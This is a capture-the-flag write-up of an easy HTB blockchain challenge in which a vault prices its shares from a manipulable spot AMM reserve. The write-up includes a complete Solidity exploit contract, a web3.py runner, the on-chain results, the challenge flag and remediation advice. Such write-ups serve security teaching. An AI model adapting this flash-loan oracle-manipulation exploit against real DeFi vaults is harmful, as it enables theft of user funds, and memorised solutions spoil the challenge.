---
title: "Caldrin's Day Away — HTB Cyber Apocalypse 2026 (The Salt Crown)"
author: "Shakir Mahmood"
category: "Blockchain"
difficulty: "Easy"
event: "HTB Cyber Apocalypse 2026 — The Salt Crown"
flag: "HTB{inquir3y_0ne_c4ldr1n_s0lv3d_6cb7256d35f3940980472ee7f2409384}"
tags: [blockchain, defi, solidity, flash-loan, oracle-manipulation]
lang: en
---
# Caldrin's Day Away — HTB Cyber Apocalypse 2026 ("The Salt Crown")

---

## The Scenario

> *Caldrin follows the noise to a small dockside **Sharehouse**, where sailors leave coin, salt, and trade goods before long voyages. In return, they receive **claim-marks** they can exchange when they return. Lately, a few visitors have arrived with modest bundles and come back soon after to collect far more than expected. The keepers call it luck from the sea, but Caldrin notices the **same pale wax on every suspicious claim** — one of those pale-waxed marks has been sent onward…*

Decoded: the Sharehouse is a **vault** (deposit assets, receive shares, redeem later). Someone deposits a little and withdraws a lot. The "pale wax" stamped on every fraudulent claim is the tell — and in the code, that wax is a **price oracle the vault blindly trusts**.

## TL;DR

`DocksideSharehouse` is an ERC-4626-style vault whose share price is derived from `recordedHoldings`. The function `recountHoldings()` sets `recordedHoldings` equal to a **spot valuation read from a fee-less constant-product AMM** (`DocksideMarket.crownReserve`) — a classic **manipulable spot oracle**. Using the on-chain **flash loan** (`GoldhandCredit`, 90M CROWN) we spike the market's `crownReserve` ~91×, call `recountHoldings()` to inflate the vault's bookkeeping, unwind the swap to repay the loan, and finally **redeem cheaply-minted shares against the inflated valuation** for a massive real payout — draining the vault below the solve threshold.

**Goal (`Setup.isSolved`):** `crownCoin.balanceOf(sharehouse) < 150_000e6` (it starts at `1_000_000e6`).

---

## 1. The Contracts

Seven Solidity files. The important mechanics:

**`TradeToken`** — a minimal ERC-20. Two are deployed: `CROWN` and `SALT`, both **6 decimals**.

**`DocksideMarket`** — a no-fee constant-product AMM (`x*y=k`) between CROWN and SALT, seeded 1,000,000e6 / 1,000,000e6 (price 1:1). It also exposes a valuation helper the vault uses as an oracle:

```solidity
function valueCargoAsOneGood(uint256 cargoMarkAmount, int128 good) external view returns (uint256) {
    uint256 reserve = good == 0 ? crownReserve : saltReserve;
    return (cargoMarkAmount * reserve) / totalCargoMarks;   // ← spot reserve, no TWAP, no guard
}
function _amountOut(uint256 amountIn, uint256 rIn, uint256 rOut) internal pure returns (uint256) {
    return (amountIn * rOut) / (rIn + amountIn);            // ← no fee → round-trips are ~free
}
```

**`GoldhandCredit`** — a single-call **flash loan** over 90,000,000e6 CROWN:

```solidity
function borrowForOneCall(uint256 amount, bytes calldata data) external {
    require(activeBorrower == address(0), "LOAN_ACTIVE");
    uint256 balanceBefore = coin.balanceOf(address(this));
    require(amount <= balanceBefore, "NOT_ENOUGH_COIN");
    coin.transfer(msg.sender, amount);
    activeBorrower = msg.sender;
    IQuayBorrower(msg.sender).onQuayLoan(amount, data);
    activeBorrower = address(0);
    require(coin.balanceOf(address(this)) >= balanceBefore, "DEBT_NOT_RETURNED");
}
```

**`PublicStampDesk`** — executes a **pre-approved** `staticcall` and returns its bytes. The only approved order (built in `Setup`) calls `valueCargoAsOneGood(SHAREHOUSE_CARGO_POSITION, 0)` — i.e. it returns the market's **crownReserve**.

**`DocksideSharehouse`** — the vault. Two accounting variables, `recordedHoldings` (assets) and `totalClaimMarks` (shares), and three relevant functions:

```solidity
function leaveGoods(uint256 crownCoinAmount) external returns (uint256 claimMarkAmount) {
    require(goldhandCredit.activeBorrower() == address(0), "LOAN_ACTIVE");
    require(travelPurseCredit[msg.sender] >= crownCoinAmount, "NO_TRAVEL_PURSE");   // deposit cap
    ...
    claimMarkAmount = (crownCoinAmount * totalClaimMarks) / recordedHoldings;       // shares minted
    crownCoin.transferFrom(msg.sender, address(this), crownCoinAmount);
    claimMarks[msg.sender] += claimMarkAmount;
    totalClaimMarks += claimMarkAmount;
    recordedHoldings += crownCoinAmount;
}

function recountHoldings(bytes calldata stampedOrder) external {
    bytes memory result = stampDesk.readStampedOrder(stampedOrder);
    recordedHoldings = abi.decode(result, (uint256));   // ← set books = spot oracle value
}

function redeemClaim(uint256 claimMarkAmount) external {
    uint256 crownCoinAmount = (claimMarkAmount * recordedHoldings) / totalClaimMarks;  // payout
    claimMarks[msg.sender] -= claimMarkAmount;
    totalClaimMarks -= claimMarkAmount;
    crownCoin.transfer(msg.sender, crownCoinAmount);   // ← real CROWN leaves the vault
}
```

Initial vault state: `recordedHoldings = 1_000_000e6`, `totalClaimMarks = 990_000e18` (held by a seeded sailor `0xBEEF`), real CROWN balance `1_000_000e6`.

`Setup.takeTravelPurse()` (callable once) mints us **10,000e6 CROWN** and credits a matching **`travelPurseCredit`**, which is the *only* thing that lets us deposit — and it caps our deposit at 10,000e6.

## 2. The Vulnerability

Three ingredients line up into a textbook **oracle-manipulation vault drain**:

1. **The share price trusts a spot oracle.** `redeemClaim` pays `shares × recordedHoldings / totalClaimMarks` in *real* CROWN, and `recordedHoldings` can be set by anyone to the AMM's **instantaneous** `crownReserve` via `recountHoldings`. No time-weighting, no sanity bound.
2. **The AMM has no fees**, so a CROWN→SALT→CROWN round-trip returns almost exactly what you put in (only integer-division dust is lost). Manipulating the price is therefore **nearly free**.
3. **A flash loan supplies the capital.** With 90M CROWN we can push `crownReserve` from 1M to ~91M for the duration of one call.

Note the deposit direction matters: we can only *raise* `crownReserve` (buy SALT with borrowed CROWN); to *lower* it we would need SALT we don't have. That's fine — inflation is exactly what we want. Deposit **before** inflating (to mint shares at the honest 1:1-ish price), then inflate `recordedHoldings`, then redeem.

### The math

Let `D` = deposit, `T₀ = 990,000e18`, `R₀ = 1,000,000e6`, borrow `B = 90,000,000e6`.

- Shares minted: `s = D · T₀ / R₀`.
- After flash-loan inflation: `recordedHoldings = crownReserve = R₀ + B = 91,000,000e6`.
- Redeem payout ≈ `s · 91,000,000e6 / (T₀ + s) ≈ D · 91` (for small `s`).

Vault real balance after our deposit is `1,000,000e6 + D`. To push it below `150,000e6` we need payout `> 850,000e6 + D`, i.e. `D·91 > 850,000e6 + D → D > ~9,445e6`. Our purse is `10,000e6`, so **`D = 9,900e6`** works (keeping `100e6` as dust buffer to repay the flash loan). Predicted end balance: **≈ 117,831e6 < 150,000e6.** ✅

## 3. The Exploit Contract

Because the flash loan calls back into `onQuayLoan`, the attacker must be a contract. It reads every address from `Setup`, so it is instance-agnostic:

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;
interface IERC20 { function approve(address,uint256) external returns(bool);
    function transfer(address,uint256) external returns(bool);
    function balanceOf(address) external view returns(uint256); }
interface ISetup { function takeTravelPurse() external;
    function buildPublicRecountOrder() external view returns (bytes memory);
    function crownCoin() external view returns(address); function saltGoods() external view returns(address);
    function sharehouse() external view returns(address); function goldhandCredit() external view returns(address);
    function quayMarket() external view returns(address); }
interface ISharehouse { function leaveGoods(uint256) external returns(uint256);
    function recountHoldings(bytes calldata) external; function redeemClaim(uint256) external; }
interface IGoldhand { function borrowForOneCall(uint256, bytes calldata) external; }
interface IMarket  { function trade(int128,int128,uint256,uint256) external returns(uint256); }

contract Exploit {
    IERC20 _crown; IERC20 _salt; ISharehouse _house; IGoldhand _gold; IMarket _market; bytes _order;

    function pwn(address s) external {
        ISetup setup = ISetup(s);
        _crown = IERC20(setup.crownCoin());
        _salt  = IERC20(setup.saltGoods());
        _house = ISharehouse(setup.sharehouse());
        _gold  = IGoldhand(setup.goldhandCredit());
        _market= IMarket(setup.quayMarket());
        _order = setup.buildPublicRecountOrder();

        setup.takeTravelPurse();                       // +10,000e6 CROWN + purse credit
        uint256 dep = 9_900e6;                         // keep 100e6 dust buffer
        _crown.approve(address(_house), dep);
        uint256 shares = _house.leaveGoods(dep);        // mint shares at honest price
        _gold.borrowForOneCall(90_000_000e6, "");       // inflate recordedHoldings (see callback)
        _house.redeemClaim(shares);                     // drain real CROWN
    }

    function onQuayLoan(uint256 amount, bytes calldata) external {
        _crown.approve(address(_market), amount);
        uint256 saltOut = _market.trade(int128(0), int128(1), amount, 0);  // CROWN->SALT: reserve up
        _house.recountHoldings(_order);                                    // recordedHoldings = crownReserve
        _salt.approve(address(_market), saltOut);
        _market.trade(int128(1), int128(0), saltOut, 0);                   // SALT->CROWN back
        _crown.transfer(address(_gold), amount);                          // repay flash loan
    }
}
```

## 4. Firing It

Deployed and driven with **web3.py** + **py-solc-x** (no Foundry needed — `solcx` downloads a solc binary and compiles from Python). Full self-contained runner:

```python
import solcx
from web3 import Web3

RPC   = "http://<HOST>:<PORT>/api/<UUID>"     # from the challenge handler (menu option 1)
PK    = "0x<PLAYER_PRIVATE_KEY>"
SETUP = "0x<SETUP_CONTRACT_ADDRESS>"

SRC = open("Exploit.sol").read()   # the contract from section 3
try: solcx.set_solc_version("0.8.20")
except Exception: solcx.install_solc("0.8.20"); solcx.set_solc_version("0.8.20")
comp = solcx.compile_source(SRC, output_values=["abi","bin"], solc_version="0.8.20")
key  = [k for k in comp if k.endswith(":Exploit")][0]
ABI, BIN = comp[key]["abi"], comp[key]["bin"]

w3   = Web3(Web3.HTTPProvider(RPC, request_kwargs={"timeout":60}))
acct = w3.eth.account.from_key(PK); me, cid = acct.address, w3.eth.chain_id
gp   = max(w3.eth.gas_price, 10**9)

def send(tx):                      # NB: build legacy tx (gasPrice at build time),
    tx["nonce"] = w3.eth.get_transaction_count(me)   # else web3 v7 forces EIP-1559 and
    s = acct.sign_transaction(tx)                    # a stray gasPrice throws at signing.
    return w3.eth.wait_for_transaction_receipt(w3.eth.send_raw_transaction(s.raw_transaction), 120)

E  = w3.eth.contract(abi=ABI, bytecode=BIN)
r  = send(E.constructor().build_transaction({"from":me,"gas":2_000_000,"gasPrice":gp,"chainId":cid}))
Ei = w3.eth.contract(address=r.contractAddress, abi=ABI)
send(Ei.functions.pwn(Web3.to_checksum_address(SETUP)).build_transaction(
        {"from":me,"gas":6_000_000,"gasPrice":gp,"chainId":cid}))
```

The on-chain result matched the prediction to the wei:

```
BEFORE: sharehouse crown = 1000000000000   isSolved False
pwn status 1  gasUsed 514019
AFTER:  sharehouse crown =  117831478365   isSolved True
```

`117,831,478,365 < 150,000,000,000` → **solved**. The flag is then returned by the challenge handler (menu option 3) / the launcher's `/api/flag`:

## Flag

`HTB{inquir3y_0ne_c4ldr1n_s0lv3d_6cb7256d35f3940980472ee7f2409384}`

---

## Root Cause & Remediation

**Root cause:** the vault used an **instantaneous, manipulable spot price** as its source of truth for asset value, and a **fee-less AMM + flash loan** made moving that price effectively free. `recountHoldings()` copying `crownReserve` into `recordedHoldings` is the single fatal line — it lets an attacker rewrite the vault's books to any value they can momentarily force onto the AMM.

**Fixes:**

1. **Never price shares off a spot reserve.** Use a manipulation-resistant oracle: a **TWAP** (time-weighted average), a Chainlink-style feed, or track internal accounting that only changes on actual deposits/withdrawals — never a value an attacker can set within one transaction.
2. **Make deposits/redemptions immune to same-block price moves.** ERC-4626 vaults should compute share price from *held balances and total supply*, not an external quote that a flash loan can distort.
3. **Bound and delay revaluation.** If external revaluation is unavoidable, cap the per-update delta and require it to persist across blocks (defeating single-transaction manipulation).
4. **Assume flash loans exist.** Any invariant that only holds "because moving the price costs capital" is broken — flash loans remove the capital constraint entirely.

**Defender's one-liner:** *If your protocol's notion of value can be rewritten inside a single transaction, a flash loan will rewrite it — for free.*

---

*Written up by Shakir Mahmood for educational and defensive purposes. HTB Cyber Apocalypse 2026 — "The Salt Crown".*

---

> **By Shakir Mahmood** — HTB & Instagram: [@sudoshaker](https://app.hackthebox.com/users/sudoshaker) · GitHub: [drengir1](https://github.com/drengir1) · LinkedIn: [Shakir Mahmoud](https://www.linkedin.com/in/shaker-mahmoud-0726ba305/)
